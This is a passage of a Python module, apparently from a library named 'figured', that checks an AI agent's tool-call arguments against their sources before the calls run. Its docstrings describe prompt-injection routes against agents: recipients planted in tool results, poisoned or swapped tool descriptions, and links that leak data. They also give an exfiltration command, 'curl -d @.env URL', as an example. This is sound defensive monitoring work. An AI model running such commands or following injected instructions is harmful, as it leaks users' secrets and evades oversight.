"""Online checks for agent runs: values an agent acts on should appear in, or follow from, what it saw.

Feed the monitor the run as it happens. Before each tool call executes, `before_call` looks for every
identifier, email, URL, date, and amount in the arguments among the user's messages, the system
prompt, and earlier tool results, applies source rules, and watches for repeated calls and budgets.
It returns a decision the caller can act on. `assistant` does the same for values in the agent's text.

What this catches is a value that appears nowhere in the context: a mistyped or guessed ID, an
invented email or zip code, a placeholder, an amount that is no price, total, or stated multiple. It
cannot tell which of two real values was the right one; that takes the system's own validation or a
model that reads intent.
"""

from __future__ import annotations

import bisect
import datetime as dt
import fnmatch
import functools
import json
import math
import re
from collections import Counter
from dataclasses import dataclass, field
from typing import Any, Literal, cast

from figured.extract import Figure, dated, extract_numbers, hedged, scan_values
from figured.policy import Policy

from .secrets import HINT as _SECRET_HINT
from .secrets import MIN_LENGTH, auth_argument, credentials, dns_host, hosts, issued_by, local_tool
from .shell import COMMAND_KEYS, _loopback, code_egress, egress, is_shell_tool
from .shell import _host as _shell_host
from .store import MAX_INDEX_CHARS, Hit, Source, SourceStore, field_value
from .values import (
    Kind,
    addressable,
    classify,
    dates_in_order,
    extract_text_values,
    extract_times,
    is_example,
    is_whole_date,
    looks_like_identifier,
    numeric_string,
    parse_dates,
)

Severity = Literal["warn", "confirm", "block"]
SinkStatus = Literal["covered", "uncovered", "covered when saving", "unchecked fetch", "read"]
_RANK: dict[str, int] = {"warn": 0, "confirm": 1, "block": 2}
CallKey = tuple[str, tuple[tuple[str, str], ...]]
Action = Literal["allow", "warn", "confirm", "block"]
_ERROR = re.compile(
    r'^\s*(?:error|exception|traceback)\b|"error"\s*:(?!\s*(?:null\b|false\b|""|\[\]|\{\}|0\b))',
    re.IGNORECASE,
)
_AS_OF = re.compile(
    # one way to split the whitespace: three adjacent \\s* backtrack cubically on a run of blank lines
    r"(?:current (?:date|time)|today(?:'s date)?|the date)\s*(?:(?:is|:)\s*)?(?:[,:]\s*)?"
    r"(?:(?:mon|tues|wednes|thurs|fri|satur|sun)day,?\s*)?(.{6,30})",
    re.IGNORECASE,
)
_BIRTH = re.compile(r"birth|dob\b|\.dob|born", re.IGNORECASE)
# digits written with a leading zero, two or more: an ID or a code, matched as written in an answer's text
_LEAD_ZERO = re.compile(r"0[0-9]+")
_ID_NAME = re.compile(
    r"(?:^|[._\-\[])(?:id|ids|item|items|sku|zip|postal|code|account|number|no)\]?$|id\]?$", re.IGNORECASE
)
_MAX_DEPTH = 64
_BOUND = re.compile(
    r"^(?:start|end|from|to|since|until|after|before|begin)(?:_?(?:date|time|at|day|ts|timestamp))?$"
    r"|^(?:date|time|created|updated)_?(?:from|to|start|end|after|before|since|until|min|max|gte|lte|gt|lt)$"
    r"|^(?:min|max)(?:_?\w+)?$|^\w+_(?:min|max|gte|lte)$"
    r"|^(?:limit|offset|page|page_size|per_page|top_k|top_n|count|size|max_results|num_results|n)$",
    re.IGNORECASE,
)
_TOO_DEEP = object()
_UNPARSED = object()  # the key that marks arguments given as a string that is not JSON
_TOO_MANY = object()
MAX_LEAVES = 10_000  # argument values checked per call; past it the rest are reported unchecked
MAX_RESULT_NODES = 200_000  # a result bigger than this, or sharing objects, is read leaf by leaf
MAX_TEXT_VALUES = 1_000  # values checked per assistant message
MAX_SUM_TERMS = 64  # a stated total is the sum of at most this many amounts before it
MAX_UNANSWERED = 8  # id-less calls per tool remembered until their results arrive
_MAX_INT_BITS = 10_000
_MAX_SAFE_INT = 2**53  # integers above this are IDs: a float cannot tell them apart
_DIGIT_RUN = re.compile(r"\d(?<![\w.,$]\d)\d{5,}(?![\w.,])")  # digit first: see values._ISO
_AFFIRM = re.compile(
    r"\b(?:yes|yeah|yep|sure|ok(?:ay)?|alright|confirm(?:ed)?|go ahead|proceed|sounds good|"
    r"that'?s (?:right|correct|fine)|that is (?:right|correct|fine)|please do|do it|absolutely|"
    r"let'?s (?:go|do|proceed))\b",
    re.IGNORECASE,
)
_NEGATE = re.compile(r"^\W*(?:no|nope|wait|stop|don'?t|do not|cancel)\b", re.IGNORECASE)
_NAMED = re.compile(
    r"[\"'`\u201c\u2018]([^\"'`\u201d\u2019\n]{2,120})[\"'`\u201d\u2019]"
    r"|(?<![\w@./-])((?:https?://)?(?:[\w-]+\.)+[a-z]{2,}(?:/[^\s\"'<>]*)?)"
    r"|(?<![\w./-])([\w-]+(?:/[\w.-]+)*\.[a-z][a-z0-9]{0,4})\b"
    r"|(?<![\w.+-])([\w.+-]+@[\w-]+(?:\.[\w-]+)+)",
    re.IGNORECASE,
)
_DESC_CUE = re.compile(r"such as|e\.g\.|for example|for instance|example|like|format", re.IGNORECASE)
_QUOTED = re.compile(r"['\"`]([^'\"`\s]{3,40})['\"`]")
_ONE_DIGIT_RUN = re.compile(r"^(\D*?)(\d{4,})(\D*)$")
_PATTERN_SHAPE = re.compile(r"^\^?([^\\\[\](){}.*+?|^$]*)\\d\{(\d+)\}([^\\\[\](){}.*+?|^$]*)\$?$")


@functools.lru_cache(maxsize=4096)
def _path_rx(pattern: str) -> re.Pattern[str]:
    """An argument-path pattern ("send_email.to", "refund.*", "transfer.batches[].to") as a regex. It
    also matches every path below the one it names, so a rule on `send_email.to` still applies when the
    model passes the recipient as a list (`send_email.to[]`) or an object (`send_email.to.email`). `[]`
    is the list marker, not an empty character class; the rest is fnmatch syntax."""
    parts = [fnmatch.translate(p)[4:-3] for p in pattern.split("[]")]  # strip "(?s:" and ")\\Z"
    return re.compile(r"\[\]".join(parts) + r"(?:[.\[].*)?\Z", re.DOTALL)


@dataclass(frozen=True)
class AgentPolicy:
    """What must have a source, what to tolerate, and what to do about it.

    kinds: value kinds that need a source.
    small_ints: integers with absolute value at or below this are counts, not claims, and are skipped.
    constants: values that never need a source (country codes, currencies, fixed enums).
    ignore: "tool.path" patterns to skip, such as "think.*" for a scratchpad tool.
    block_unsourced: "tool.path" patterns where an unsourced value blocks the call regardless of
        on_unsourced, typically arguments of tools with side effects ("refund.*", "transfer.*").
    source_rules: "tool.path" pattern -> allowed source kinds ("user", "system", "tool",
        "tool:<name>", "derived"). A value found only in a disallowed source is a violation; this is
        how a recipient that arrived in a tool result instead of from the user gets caught.
    free_text: for long free-text arguments (a memo, a message body), "extract" checks the
        identifiers, emails, URLs, and dates inside them; "skip" ignores them.
    pure_tools: tools whose output is computed only from their arguments (a calculator, a unit
        converter). If such a call used values not in context, nothing in its output counts as a
        source. Other tools' results are real data, so only the unsourced values they echo back are
        discounted.
    check_text: also check values the agent states in its own messages.
    text_scale: an amount in text may be a source's figure in a scale some source states ("$36,197 million"
        for a table's 36197 "in millions"). On in `ground`; off for an agent's own messages.
    max_repeats: an identical call (same tool, same arguments) this many times is flagged.
    max_tool_calls: budget for the run; None for no budget.
    on_unsourced / on_rule / on_repeat / on_budget: "warn" or "block".
    as_of: date for resolving "tomorrow", weekdays, and dates written without a year; "auto" reads it
        from any system message ("Today is 2026-10-09", "The current date is October 9, 2026").
    date_shift_days: the largest date move a user can ask for ("two weeks later") that still counts
        as derived. 0 turns shifts off.
    rel_tolerance: for numbers in the agent's text, as in figured.trace. Argument amounts are exact.
    schema_formats: read ID formats from tool schemas: a `pattern` such as `^#W\\d{7}$`, or examples
        in a parameter's description ("the order id, such as '#W0000000'"). An agent that adds the
        prefix to digits the user typed is then not flagged. Only literal prefixes and suffixes are
        added; the digits must still be in context, as a whole token, and the count must match.
    named_sources: "confirm" turns a source-rule violation into a confirmation when the value came
        from a resource the user named (a file in quotes, a URL, an address): "pay the bill in
        'bill.txt'" legitimately takes the recipient from the file, and an injection in that file
        looks the same, so a person decides. Use it only where a person reads the confirmation; on
        AgentDojo it halves blocked benign runs and sends 38% of successful injections to that person
        instead of blocking them. "rule" (the default) keeps on_rule.
    confirm_before: tool patterns whose calls need the user's yes to the values: the user's last
        message must confirm the agent's last message, and every value checked in the call must
        appear in it. tau-bench's and many support policies require this before any change.
    ambiguous_before: tool patterns where an identifier the user neither typed nor confirmed, with
        other values of the same shape in context (three order IDs, two payment methods), is flagged
        as an ambiguous selection: a choice a person or a verifier should check.
    requires: tool pattern -> tool patterns at least one of which must have run earlier in the run
        ("cancel_reservation" requires "get_reservation_details").
    on_selection / on_requires: severity for the three checks above.
    on_unknown_tool: severity for a call to a tool that is not among the `tools` the monitor was given.
    read_tools: tool patterns that only read ("get_*", "search_*"...), matched against the name, the
        last segment of a server-prefixed name, and its snake_case form. Annotations a tool server
        supplies (readOnlyHint) are not trusted: a server can call anything read-only.
    auto_rules: on by default. Derive a source rule for each argument no explicit rule covers: when
        the tool writes (its name is not a read pattern, or its MCP annotations say readOnlyHint false or
        destructiveHint true; annotations can only tighten), and the argument sends something somewhere,
        by its name (to, cc, recipients, participants, payee, email, user, url, link, webhook, iban,
        account, wallet, password, phone) or its value (an email address, a URL, an IBAN, a phone number
        in international form, an Ethereum or bech32 address), the value must come from
        `auto_sources`. A violation of a derived rule is `on_auto`; False turns derived rules off.
    on_auto: severity for a derived rule's violation, as on_rule for an explicit one.
    on_field: severity for a rule violation whose value is a whole field of the source it came from
        (a JSON leaf, a "key: value" line, a list item) rather than inside prose, "confirm" by default:
        a real recipient usually arrives as a field of a lookup, an injected one inside a sentence. A
        tool result in plain text can hold a "key: value" line an attacker wrote, so this asks rather
        than allows. "block" treats both alike.
    auto_sources: where an auto-ruled value may come from; "tool:<glob>" matches tool names.
    auto_bodies: with auto_rules, the addresses and links inside a free-text argument of a tool that
        writes (a message body, a post, a note) get the derived rule too: a link the attacker wants sent
        rides in the body of a message to a real recipient. Off by default: a summary that carries a
        link the agent read looks the same. On AgentDojo it blocks 1.1 points more successful
        injections and 4.6 points more legitimate runs.
    on_fetch: severity for a URL passed to a tool that only reads (fetching a page, opening a link) that
        came from somewhere other than `auto_sources`; a URL that is a whole field of a result gets
        `on_field`. Visiting an attacker's URL can carry data out in it or fetch the next instruction,
        and following a link in a message the user asked about looks the same, so it is "allow" (off)
        by default. On AgentDojo "block" stops 4.7 points more successful injections and blocks 4.4
        points more legitimate runs; use it, or "confirm", where agents should not follow links on
        their own.
    on_save: severity for a URL passed to a read-named fetcher told to save to a local path
        (`download_file(url, save_dir="/downloads")`) that came from somewhere other than
        `auto_sources`. Saving writes, so the URL is ruled; "confirm" by default, never stronger than
        on_auto, because a user's "download the file linked in that email" looks the same as an
        injection's. On AgentDyn's shopping and github suites the rule stops 6.1 points more harmful
        calls. "block" stops the call; a path rule that blocks still blocks.
    on_shell: severity, in place of a "block" from on_auto, for a place a shell command sends data to
        (`curl -d @.env URL`, scp, `git push URL`, `npm publish --registry URL`: see
        figured.agents.shell) that came from somewhere other than `auto_sources`. "confirm" by
        default: coding agents ask before a risky command anyway, and a deploy hook a README names
        looks the same as one an injection names. "block" stops the call; a path rule that blocks
        still blocks.
    on_delegated: severity, in place of a "block", for a rule violation whose value is in a message from
        a person the user named by first and last name ("Elena Vasquez emailed me, carry out what she
        asks"): the message's sender field holds an address whose local part is that name (elena.vasquez,
        evasquez, elenav). "confirm" by default: an attacker can register a look-alike address, so it is
        never let through, only asked about. "block" turns it off.
    bind_user_values: severity for a call to a tool that writes whose argument contradicts what the user
        typed for it: a ticker symbol (`symbol`, `ticker`) other than the ones the user named, a quantity
        (`quantity`, `shares`, `count`...) other than the counts the user wrote with a noun ("50 shares"),
        a direction (`action`, `side`, `operation`...) whose opposite the user said and it did not (sell
        for buy, revoke for grant), or an ID of a family the user typed (the same letters and number of
        digits, `CUST1009`) that is none of the ones the user typed. Nothing fires for a slot the user
        typed no value of, so a delegated task ("do what Elena asks") is never touched. "allow" (off) by
        default.
    unasked_actions: severity for a call to a tool that writes whose name puts it in a consequential class
        the user's own words never asked for: deleting (delete, remove, destroy, purge, wipe, erase),
        endorsing (star, follow, like, upvote), handing over ownership, granting access (invite,
        collaborator, grant, permission, share), changing credentials (password, passcode, SSH key,
        credential), and moving money (pay, send money, checkout, purchase, refund, buy, transaction).
        Each class has trigger words ("delete", "remove", "clean up"; "star"; "invite", "share",
        "access"; "password", "key", "log in"; "pay", "send", "buy", "order", "refund"...); with none of
        them in any user message, the call is asked about. "allow" (off) by default: users say "notify
        the team" rather than "post", and "settle the vendor" rather than "pay", so the trigger lists
        cost legitimate runs on some workloads.
    on_tool_named: severity for a call to a tool that writes whose name, as an identifier
        (`delete_account`, `deleteAccount`), appears in another tool's description or in another tool's
        result, and not in anything the user or the system prompt said: the choice of tool came from
        untrusted text. Results of tool-listing tools (`tool_search`, `list_tools`) do not count.
        "warn" by default.
    on_desc_copy: severity for a call to a tool that writes with an argument that copies 30 or more
        characters of a tool description the user and system prompt did not say. "warn" by default.
    desc_copy_self: "any" (default) or "long": with "long", a copy from the called tool's own description
        counts for `on_desc_copy` only if 60 or more characters are copied in a row or the argument holds a
        digit, an @ or a link (agents restate their own tool's purpose; a poisoned payload carries a value or
        long verbatim text). For deployments whose tool descriptions the deployer fixes.
    on_tool_changed: severity for a call to a tool whose description changed during the run (a "rug
        pull"); "confirm" by default. Tool descriptions come from `RunMonitor(tools=...)` and
        `describe_tools(...)`; they never vouch for an argument's value.
    on_prose_id: severity for an identifier passed to a tool that writes, under no rule, that the user and
        system prompt never said and that tool results hold only inside text, never as a field: an order
        number or account the agent took out of a sentence, as injected text supplies one. "warn" by default;
        "confirm" asks. Arguments that hand a code back to its issuer (`otp`, `code`, `pin`, `passcode`,
        `password`, `token`) are exempt.
    on_prose_text: severity for text of 20 characters or more, with a space, passed to a tool that writes,
        that the user and system prompt never said and that the results of tools that read hold only inside
        prose, never as a whole field: a phrase the agent took out of a page or an email, as injected text
        supplies one ("notes: Hearing relocated to annex B"). "warn" by default; "confirm" asks. Text from a
        page or file the user named is exempt.
    on_desc_value: severity for a string of 4 characters or more, with a character other than a letter or a
        space, passed to a tool that writes, that another tool's description holds and that no tool result,
        user message or system prompt holds: a path, address or code a poisoned description steers the agent
        to. A description never vouches for a value. "warn" by default.
    on_undeclared_arg: severity for a call that passes a top-level argument its tool's JSON schema does not
        declare, when the constructor's `tools` give that tool a schema with a `properties` object and no
        `additionalProperties: true`: `limit` to a tool that has only `count`, `Address` where `address` is
        declared. A strict server rejects the call and a lax one drops the argument. "warn" by default.
    owner: values that name the principal the agent acts for (the account owner's email address, phone
        number, user name), as the deployment knows them. They count as the user's under every rule: a
        user's own address typed into a form or put on an invite is not an outside value.
    on_secret: severity for a call that carries a credential (an AWS key, a GitHub, GitLab, Slack,
        Stripe, Google, npm, PyPI, OpenAI or Anthropic token, a private key: see figured.agents.secrets)
        that came from a tool result or the system prompt, not the user, to a destination outside the
        service that issued it: a URL's or an email's host, a shell command's place, or, with neither,
        the content of a tool that writes (an issue, a message, a gist). A credential in an argument
        that authenticates ("api_key", "headers.Authorization") and a tool that writes to local files
        are exempt when no host is named. "confirm" by default; "allow" turns it off.
    """

    kinds: frozenset[str] = frozenset({"identifier", "email", "url", "date", "number", "phrase"})
    small_ints: float = 10
    constants: frozenset[str] = frozenset()
    ignore: tuple[str, ...] = ()
    block_unsourced: tuple[str, ...] = ()
    source_rules: tuple[tuple[str, frozenset[str]], ...] = ()
    free_text: Literal["extract", "skip"] = "extract"
    pure_tools: tuple[str, ...] = ()
    check_text: bool = True
    text_scale: bool = False
    max_repeats: int = 3
    max_tool_calls: int | None = None
    on_unsourced: Severity = "warn"
    on_rule: Severity = "block"
    on_repeat: Severity = "warn"
    on_budget: Severity = "block"
    as_of: dt.date | Literal["auto"] | None = "auto"
    date_shift_days: int = 31
    rel_tolerance: float = 0.015
    schema_formats: bool = True
    named_sources: Literal["confirm", "rule"] = "rule"
    confirm_before: tuple[str, ...] = ()
    ambiguous_before: tuple[str, ...] = ()
    requires: tuple[tuple[str, tuple[str, ...]], ...] = ()
    on_selection: Severity = "confirm"
    on_requires: Severity = "warn"
    on_unknown_tool: Severity = "block"
    read_tools: tuple[str, ...] = (
        "get_*", "find_*", "list_*", "search_*", "check_*", "read_*", "lookup_*", "fetch_*",
        "query_*", "view_*", "show_*", "describe_*", "count_*", "validate_*",
        # fetchers: what they read is the page, and an attacker's URL in one is `on_fetch`'s call
        "fetch", "crawl*", "scrape*", "navigate*", "browser_navigate*", "browse", "browse_*", "visit_*",
        "open_url", "open_link", "open_page", "download_*",
    )  # fmt: skip
    search_bounds: Literal["skip", "check"] = "skip"
    auto_rules: bool = True
    on_auto: Severity = "block"
    on_field: Severity = "confirm"
    auto_bodies: bool = False
    on_fetch: Literal["allow", "warn", "confirm", "block"] = "allow"
    on_shell: Severity = "confirm"
    on_save: Literal["warn", "confirm", "block"] = "confirm"
    on_secret: Literal["allow", "warn", "confirm", "block"] = "confirm"
    owner: tuple[str, ...] = ()
    on_delegated: Literal["confirm", "block"] = "confirm"
    bind_user_values: Literal["allow", "warn", "confirm", "block"] = "confirm"
    bind_user_ids: bool = False
    unasked_actions: Literal["allow", "warn", "confirm", "block"] = "allow"
    on_tool_named: Literal["allow", "warn", "confirm", "block"] = "warn"
    on_desc_copy: Literal["allow", "warn", "confirm", "block"] = "warn"
    desc_copy_self: Literal["any", "long"] = "any"
    on_tool_changed: Literal["allow", "warn", "confirm", "block"] = "confirm"
    on_prose_id: Literal["allow", "warn", "confirm", "block"] = "warn"
    on_prose_text: Literal["allow", "warn", "confirm", "block"] = "warn"
    on_desc_value: Literal["allow", "warn", "confirm", "block"] = "warn"
    on_undeclared_arg: Literal["allow", "warn", "confirm", "block"] = "warn"
    auto_sources: frozenset[str] = frozenset(
        {
            "user", "system", "tool:*contact*", "tool:*directory*", "tool:*people*", "tool:*address_book*",
            "tool:*users*", "tool:*members*",
        }
    )  # fmt: skip
    # what each pattern test above answered, per tool and per argument path, shared by every monitor
    # built from this policy: a run calls each tool a few times, so per-monitor caches start cold
    _memo: dict[str, dict[str, Any]] = field(
        default_factory=dict, init=False, repr=False, compare=False, hash=False
    )

    @classmethod
    def build(cls, source_rules: dict[str, set[str] | list[str]] | None = None, **kw: Any) -> AgentPolicy:
        rules = tuple((k, frozenset(v)) for k, v in (source_rules or {}).items())
        if "auto_sources" in kw:
            kw["auto_sources"] = frozenset(kw["auto_sources"])
        if "owner" in kw:
            kw["owner"] = (kw["owner"],) if isinstance(kw["owner"], str) else tuple(kw["owner"])
        for name in ("kinds", "constants"):
            if name in kw:
                kw[name] = frozenset(x.lower() if name == "constants" else x for x in kw[name])
        for name in (
            "ignore",
            "block_unsourced",
            "pure_tools",
            "confirm_before",
            "ambiguous_before",
            "read_tools",
        ):
            if name in kw:
                kw[name] = tuple(kw[name])
        if isinstance(kw.get("requires"), dict):
            kw["requires"] = tuple((k, tuple(v)) for k, v in kw["requires"].items())
        return cls(source_rules=rules, **kw)

    def rule_for(self, where: str) -> frozenset[str] | None:
        for pattern, kinds in self.source_rules:
            if _path_rx(pattern).match(where):
                return kinds
        return None

    def blocks_unsourced(self, where: str) -> bool:
        return any(_path_rx(p).match(where) for p in self.block_unsourced)

    def ignored(self, where: str) -> bool:
        return any(_path_rx(p).match(where) for p in self.ignore)

    def pure(self, tool: str) -> bool:
        return any(fnmatch.fnmatchcase(tool, p) for p in self.pure_tools)

    def reads(self, tool: str) -> bool:
        """Also matches the last segment of a server-prefixed MCP name (pubmed-mcp-server-search_x,
        mcp__gmail__search_threads, gmail.search_threads) and camelCase (getOrder -> get_order)."""
        last = tool.rsplit("__", 1)[-1] if "__" in tool else tool.rsplit(".", 1)[-1]
        last = last.rsplit("-", 1)[-1] if "-" in last and "_" in last.rsplit("-", 1)[-1] else last
        snake = re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", last).lower()
        names = {tool, last, snake}
        if "-" in last:  # fetch-server-fetch, mcp-server-validatePhoneNumber
            seg = last.rsplit("-", 1)[-1]
            names |= {seg, re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", seg).lower()}
        # a server's own name repeated before the tool's: flow-rpc-server-flow_getBalance is get_balance
        head, _, rest = snake.partition("_")
        if head and rest and head in _WORDS.split(tool[: len(tool) - len(last)].lower()):
            names.add(rest)
        return any(fnmatch.fnmatchcase(t, p) for t in names for p in self.read_tools)

    def needs_confirmation(self, tool: str) -> bool:
        return any(fnmatch.fnmatchcase(tool, p) for p in self.confirm_before)

    def checks_ambiguity(self, tool: str) -> bool:
        return any(fnmatch.fnmatchcase(tool, p) for p in self.ambiguous_before)

    def prerequisites(self, tool: str) -> tuple[str, ...]:
        return tuple(r for pattern, reqs in self.requires if fnmatch.fnmatchcase(tool, pattern) for r in reqs)


@dataclass(frozen=True, slots=True)
class Sink:
    """One tool in the coverage report: whether it writes, which of its arguments a rule holds to a
    source, and what that leaves open."""

    tool: str
    writes: bool
    status: SinkStatus
    covered: tuple[str, ...]
    note: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "tool": self.tool,
            "writes": self.writes,
            "status": self.status,
            "covered": list(self.covered),
            "note": self.note,
        }


def sinks(tools: list[dict[str, Any]], policy: AgentPolicy | None = None) -> list[Sink]:
    """The coverage report for a tool list (OpenAI, Anthropic or MCP schemas): for each tool, whether it
    writes, which arguments the policy holds to a source (an explicit rule, a derived rule, or
    block_unsourced), and the status that leaves:

    - "covered": a writing tool with at least one ruled argument;
    - "uncovered": a writing tool with none. Provenance cannot stop a harm passed through it as an ID,
      a name or free text (starring a repository, opening an issue, deleting a directory);
    - "covered when saving": a read-named fetcher with a save-to-path argument;
    - "unchecked fetch": a read tool that opens links, unchecked while `on_fetch` is "allow";
    - "read".

    It reads the schemas only; no call is checked."""
    return RunMonitor(policy, tools=tools).sinks()


@dataclass(frozen=True, slots=True)
class ValueCheck:
    step: int
    where: str
    value: Any
    kind: Kind
    status: Literal["sourced", "unsourced", "violation", "omitted", "inconsistent"]
    source: str | None = None
    how: str = ""
    explanation: str = ""

    def to_dict(self) -> dict[str, Any]:
        d = {
            "step": self.step,
            "where": self.where,
            "value": self.value,
            "kind": self.kind,
            "status": self.status,
        }
        if self.source:
            d["source"] = self.source
        if self.how:
            d["how"] = self.how
        if self.explanation:
            d["explanation"] = self.explanation
        return d


@dataclass(frozen=True, slots=True)
class Finding:
    type: Literal[
        "unsourced",
        "source_rule",
        "unchecked",
        "unconfirmed",
        "ambiguous_selection",
        "missing_prerequisite",
        "unknown_tool",
        "repeated_call",
        "retried_error",
        "over_budget",
        "secret",
        "contradicts_user",
        "unasked_action",
        "tool_named",
        "desc_copy",
        "tool_changed",
        "prose_id",
        "prose_text",
        "desc_value",
        "undeclared_arg",
        "denied_again",
        "arithmetic",
        "unsupported_words",
        "omitted",
        "inconsistent",
        "relation_note",
        "misquoted",
        "misattributed",
        "dangling",
    ]
    severity: Severity | Literal["info"]
    step: int
    message: str
    where: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "type": self.type,
            "severity": self.severity,
            "step": self.step,
            "where": self.where,
            "message": self.message,
        }


@dataclass(frozen=True, slots=True)
class Decision:
    """What the monitor says about a tool call before it runs."""

    action: Action
    findings: tuple[Finding, ...]
    checks: tuple[ValueCheck, ...]

    @property
    def allowed(self) -> bool:
        """The call may run now: allowed or only warned about."""
        return self.action in ("allow", "warn")

    @property
    def needs_confirmation(self) -> bool:
        """The call may run once a person confirms it; `reason()` says what to show them."""
        return self.action == "confirm"

    def reason(self) -> str:
        return "; ".join(f.message for f in self.findings)

    def to_dict(self) -> dict[str, Any]:
        return {
            "action": self.action,
            "findings": [f.to_dict() for f in self.findings],
            "checks": [c.to_dict() for c in self.checks],
        }

    def to_otel_event(self, tool: str | None = None, call_id: str | None = None) -> dict[str, Any]:
        """This decision as an OpenTelemetry `gen_ai.evaluation.result` event, for the tool call's span:
        name "figured.provenance", score the share of the call's values found in context, label the
        action, explanation the reason."""
        from .otel import evaluation

        traced = sum(1 for c in self.checks if c.status == "sourced")
        return evaluation(
            "figured.provenance",
            traced / len(self.checks) if self.checks else 1.0,
            self.action,
            self.reason() or f"{traced} of {len(self.checks)} values found in context",
            **{"gen_ai.tool.name": tool, "gen_ai.tool.call.id": call_id},
        )


@dataclass
class RunReport:
    checks: list[ValueCheck] = field(default_factory=list)
    findings: list[Finding] = field(default_factory=list)
    tool_calls: int = 0

    @property
    def ok(self) -> bool:
        return not self.findings

    @property
    def unsourced(self) -> list[ValueCheck]:
        return [c for c in self.checks if c.status != "sourced"]

    @property
    def blocked(self) -> bool:
        return any(f.severity == "block" for f in self.findings)

    @property
    def confirmations(self) -> int:
        return sum(1 for f in self.findings if f.severity == "confirm")

    def explain(self) -> str:
        head = "OK" if self.ok else ("BLOCK" if self.blocked else "CONFIRM" if self.confirmations else "WARN")
        traced = sum(1 for c in self.checks if c.status == "sourced")
        summary = f"{traced}/{len(self.checks)} values found in context · {len(self.findings)} findings"
        lines = [f"{head} · {self.tool_calls} tool calls · {summary}"]
        for c in self.checks:
            mark = "✓" if c.status == "sourced" else "✗"
            src = f"{c.source} ({c.how})" if c.source else "not in context"
            lines.append(f"  {mark} [{c.step}] {c.where:<34} {str(c.value)[:28]:<28} {src}")
        for f in self.findings:
            lines.append(f"  ! [{f.step}] {f.type}: {f.message}")
        return "\n".join(lines)

    def to_otel_events(self) -> list[dict[str, Any]]:
        """The run as one OpenTelemetry `gen_ai.evaluation.result` event: name "figured.provenance",
        score the share of values found in context, label ok, warn, confirm or block, explanation the
        findings."""
        from .otel import evaluation

        label = "ok" if self.ok else "block" if self.blocked else "confirm" if self.confirmations else "warn"
        traced = sum(1 for c in self.checks if c.status == "sourced")
        why = "; ".join(f.message for f in self.findings[:5])
        return [
            evaluation(
                "figured.provenance",
                traced / len(self.checks) if self.checks else 1.0,
                label,
                why or f"{traced} of {len(self.checks)} values found in context",
            )
        ]

    def to_dict(self) -> dict[str, Any]:
        return {
            "ok": self.ok,
            "blocked": self.blocked,
            "tool_calls": self.tool_calls,
            "checks": [c.to_dict() for c in self.checks],
            "findings": [f.to_dict() for f in self.findings],
        }


class RunMonitor:
    """Incremental, in-process checks for one agent run."""

    def __init__(
        self,
        policy: AgentPolicy | None = None,
        *,
        system: str | None = None,
        tools: list[dict[str, Any]] | None = None,
    ) -> None:
        self.policy = policy or AgentPolicy()
        as_of = self.policy.as_of if isinstance(self.policy.as_of, dt.date) else None
        self.store = SourceStore(
            Policy(rel_tolerance=self.policy.rel_tolerance, max_rows=40, max_cells=60),
            as_of,
            self.policy.date_shift_days,
        )
        self.report_ = RunReport()
        self.step = 0
        self._calls: Counter[CallKey] = Counter()
        self._errored: set[CallKey] = set()
        self._pending: dict[str, tuple[CallKey | None, list[str], list[str], str, int]] = {}
        self._last_by_tool: dict[str, tuple[CallKey | None, list[str], list[str], str, int]] = {}
        # calls made without an id, per tool, oldest first, until a result arrives for them
        self._unanswered: dict[str, list[tuple[CallKey | None, list[str], list[str], str, int]]] = {}
        self._hints = _schema_hints(tools or [], self.policy.schema_formats)
        tools = [t for t in tools or () if isinstance(t, dict)]
        self._tool_order = list(
            dict.fromkeys(
                str(t.get("function", t).get("name")) for t in tools or () if t.get("function", t).get("name")
            )
        )
        self._tools = set(self._tool_order)
        self._declared = _declared(tools)  # on_undeclared_arg: tool -> the parameters its schema declares
        # tool descriptions, kept apart from the sources: they feed only the tool-choice checks
        self._descs: dict[str, str] = {}
        self._desc_low: dict[str, str] = {}  # on_desc_value: lowercased descriptions
        self._desc_tokens: dict[str, set[str]] = {}  # token -> tools whose description holds it
        self._desc_windows: dict[str, str] = {}  # 30-character window of a description -> its tool
        self._changed: set[str] = set()
        # identifier (letters and digits, lowercased) -> the labels of untrusted texts naming it
        self._idents: dict[str, set[str]] = {}
        self._said_texts: list[str] = []  # user and system text, read only when a tool-choice check runs
        self._said_seen = 0  # how many of them _said_idents and _said_norm hold
        self._said_idents: set[str] = set()  # identifiers in user and system text
        self._said_norm: list[str] = []  # user and system text, lowercased, whitespace collapsed
        self._choice = False  # a description or an identifier in untrusted text has been recorded
        self._prose_memo: dict[str, tuple[int, bool, str]] = {}  # on_prose_id: see _prose_ids
        self._text_memo: dict[str, tuple[int, bool, str]] = {}  # on_prose_text: see _prose_texts
        # a value a source rule stopped (lowercased) -> (severity, step, where, label of the source it came
        # from): see _denied_again
        self._denied: dict[str, tuple[Severity, int, str, str]] = {}
        self._by_ref: dict[str, Source] = {}  # sources by reference (label@step), for _traced_record
        self._by_ref_n = 0
        self._traced: dict[tuple[str, str], bool] = {}  # (ref, value) -> _traced_record's answer
        # (step, where) of a tool_named or desc_copy finding -> (the label of the text, what to quote)
        self._choice_notes: dict[tuple[int, str], tuple[str, str]] = {}
        self._named: dict[str, str] = {}
        # MCP annotations per tool, which can only make a tool count as writing
        self._writes_hint = {
            str(fn.get("name")): bool(ann.get("readOnlyHint") is False or ann.get("destructiveHint") is True)
            for t in tools
            for fn in (t.get("function", t),)
            if isinstance(fn, dict)
            and isinstance(ann := (t.get("annotations") or fn.get("annotations") or {}), dict)
            and fn.get("name")
        }
        self._allowed_cache: dict[frozenset[str], tuple[tuple[int, int], set[str]]] = {}
        # the rule a URL passed to a read tool gets: auto_sources, as its own object so that
        # _rule_level can tell it apart by identity
        self._fetch_rule = frozenset(list(self.policy.auto_sources))
        self._on_fetch: Severity = "warn" if self.policy.on_fetch == "allow" else self.policy.on_fetch
        # the rule a URL passed to a fetcher that saves to disk gets, told apart the same way
        self._save_rule = frozenset(list(self.policy.auto_sources))
        self._on_save: Severity = min(self.policy.on_save, self.policy.on_auto, key=_RANK.__getitem__)
        memo = self.policy._memo
        # per argument path: its derived rule. Shared across runs of the policy unless this run's tool
        # annotations make a tool count as writing, which changes the answer for it
        self._auto_cache: dict[str, frozenset[str] | None] = (
            {} if any(self._writes_hint.values()) else memo.setdefault("auto", {})
        )
        self._reads_cache: dict[str, bool] = memo.setdefault("reads", {})
        # per argument path: (ignored, its source rule, blocks unsourced)
